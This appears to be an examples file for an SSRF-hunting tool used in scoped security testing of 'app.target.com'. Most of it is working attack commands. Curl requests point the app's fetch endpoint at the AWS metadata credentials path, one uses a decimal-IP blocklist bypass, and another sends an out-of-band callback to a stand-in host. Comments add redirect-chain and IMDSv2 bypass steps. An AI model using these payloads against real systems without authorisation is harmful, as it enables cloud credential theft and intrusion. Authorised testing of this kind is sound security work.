# ssrf-hunt — Examples

Target `app.target.com` in scope. OOB endpoint: your interactsh/collaborator URL `oob.example`.

## Example 1 — Find URL params + OOB confirm

```bash
D=target.com
OUT=outputs/vulns/$D

grep -Ei '(url|uri|link|webhook|callback|fetch|proxy|import|avatar|image|src|feed|redirect)=' \
  outputs/enumeration/$D/params-per-endpoint.txt | sort -u > $OUT/ssrf-candidates.txt

# OOB probe on a webhook param
curl -s -w '\n%{http_code}\n' -b 'session=you' -X POST "https://app.$D/api/webhooks" \
  -H 'Content-Type: application/json' \
  -d '{"url":"https://oob.example/ssrf-test-1"}'
# watch collaborator for the callback -> confirmed blind SSRF
```

## Example 2 — Metadata + bypass probes (only via the app's fetch)

```bash
# AWS IMDSv1 direct
curl -s -X POST "https://app.$D/api/fetch" -H 'Content-Type: application/json' \
  -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'
# blocklist bypass: decimal IP
curl -s -X POST "https://app.$D/api/fetch" -H 'Content-Type: application/json' \
  -d '{"url":"http://2852039166/latest/meta-data/"}'
# redirect chain: your server 302 -> http://169.254.169.254/...
# IMDSv2 (if fetch supports PUT+headers): PUT /latest/api/token then GET with X-aws-ec2-metadata-token
```

## Example 3 — Lead entry

```json
{ "endpoint": "https://app.target.com/api/fetch", "param": "url", "oob": true,
  "target": "metadata", "bypass": "decimal-IP", "proof": "callback received + IMDS role name returned (creds redacted)",
  "severity_hint": "critical" }
```

Log to `ssrf-leads.json` + `notes/session-<date>.md`.
